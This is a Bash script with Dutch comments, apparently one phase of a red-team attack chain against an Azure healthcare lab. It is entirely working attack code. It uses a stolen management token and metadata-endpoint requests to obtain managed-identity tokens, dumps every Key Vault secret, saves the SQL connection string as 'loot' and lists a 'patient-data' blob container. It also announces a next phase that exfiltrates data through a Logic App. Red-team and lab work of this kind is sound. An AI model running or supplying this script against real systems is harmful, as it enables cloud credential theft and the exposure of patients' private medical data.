#!/usr/bin/env bash
# ============================================================
# Fase 6 — Lateral Movement: Key Vault + Storage via stolen token
# MITRE: T1552.005 (Key Vault) + T1530 (Data from Cloud Storage)
# TACTIC: Credential Access / Collection
# ============================================================
# Wat dit script doet:
#   1. Alle secrets uit Key Vault ophalen (incl. SQL connection string)
#   2. Patiëntgegevens downloaden van Storage Account blob-container
#
# Vereisten: ARM_TOKEN ingesteld (uit fase 5)

set -euo pipefail

RESOURCE_GROUP="${1:-healthbridge-lab-rg}"
SUBSCRIPTION_ID="${2:-}"
LOOT_DIR="$(dirname "$0")/../loot"
mkdir -p "$LOOT_DIR"

ARM_TOKEN="${ARM_TOKEN:-$(cat "$LOOT_DIR/managed_identity_token.txt" 2>/dev/null || echo '')}"

if [ -z "$ARM_TOKEN" ]; then
    echo "FOUT: ARM_TOKEN niet ingesteld. Voer eerst fase 5 uit."
    exit 1
fi

echo "==> Fase 6: Lateral movement — Key Vault + Storage"
echo "    MITRE: T1552.005 + T1530"
echo ""

# --- Stap 6a: Key Vault naam ophalen ---
echo "==> Key Vault opzoeken in resource group: $RESOURCE_GROUP ..."
KV_NAME=$(curl -sf \
    -H "Authorization: Bearer $ARM_TOKEN" \
    "https://management.azure.com/subscriptions/${SUBSCRIPTION_ID}/resourceGroups/${RESOURCE_GROUP}/providers/Microsoft.KeyVault/vaults?api-version=2023-07-01" \
    | python3 -c "import sys,json; vaults=json.load(sys.stdin)['value']; print(vaults[0]['name']) if vaults else print('')")

echo "    Key Vault: $KV_NAME"

# --- Stap 6b: Key Vault data-plane token ophalen ---
echo "==> Key Vault access-token ophalen..."
KV_TOKEN=$(curl -sf \
    -H "Metadata: true" \
    "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net/")
KV_ACCESS_TOKEN=$(echo "$KV_TOKEN" | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")

# --- Stap 6c: Alle secrets ophalen ---
echo "==> Alle secrets uit Key Vault '$KV_NAME' ophalen..."
SECRETS=$(curl -sf \
    -H "Authorization: Bearer $KV_ACCESS_TOKEN" \
    "https://${KV_NAME}.vault.azure.net/secrets?api-version=7.4")

echo "$SECRETS" | python3 -c "
import sys, json, subprocess, os
data   = json.load(sys.stdin)
loot   = os.environ.get('LOOT_DIR', '/tmp')
kv     = os.environ.get('KV_NAME', 'unknown')
token  = os.environ.get('KV_ACCESS_TOKEN', '')

for secret in data.get('value', []):
    name = secret['id'].split('/')[-1]
    print(f'  Secret gevonden: {name}')
" LOOT_DIR="$LOOT_DIR" KV_NAME="$KV_NAME" KV_ACCESS_TOKEN="$KV_ACCESS_TOKEN"

# SQL connection string ophalen
SQL_SECRET=$(curl -sf \
    -H "Authorization: Bearer $KV_ACCESS_TOKEN" \
    "https://${KV_NAME}.vault.azure.net/secrets/sql-connection-string?api-version=7.4" \
    | python3 -c "import sys,json; print(json.load(sys.stdin)['value'])")

echo "$SQL_SECRET" > "$LOOT_DIR/sql_connection_string.txt"
echo "    SQL connection string opgeslagen: $LOOT_DIR/sql_connection_string.txt"

# --- Stap 6d: Storage Account patiëntgegevens downloaden ---
echo ""
echo "==> Storage Account token ophalen..."
STORAGE_TOKEN=$(curl -sf \
    -H "Metadata: true" \
    "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://storage.azure.com/")
SA_ACCESS_TOKEN=$(echo "$STORAGE_TOKEN" | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")

SA_NAME=$(curl -sf \
    -H "Authorization: Bearer $ARM_TOKEN" \
    "https://management.azure.com/subscriptions/${SUBSCRIPTION_ID}/resourceGroups/${RESOURCE_GROUP}/providers/Microsoft.Storage/storageAccounts?api-version=2023-01-01" \
    | python3 -c "import sys,json; accts=json.load(sys.stdin)['value']; print(accts[0]['name']) if accts else print('')")

echo "    Storage Account: $SA_NAME"
echo "==> Patiëntgegevens downloaden van blob-container 'patient-data'..."

curl -sf \
    -H "Authorization: Bearer $SA_ACCESS_TOKEN" \
    -H "x-ms-version: 2023-01-03" \
    "https://${SA_NAME}.blob.core.windows.net/patient-data?restype=container&comp=list" \
    -o "$LOOT_DIR/patient_data_listing.xml"

echo "    Blob-listing opgeslagen: $LOOT_DIR/patient_data_listing.xml"
echo ""
echo "==> Lateral movement voltooid. Loot in: $LOOT_DIR/"
ls -la "$LOOT_DIR/"
echo ""
echo "==> Volgende stap: fase 7 — exfiltratie via Logic App (07_logic_app_exfil.ps1)"
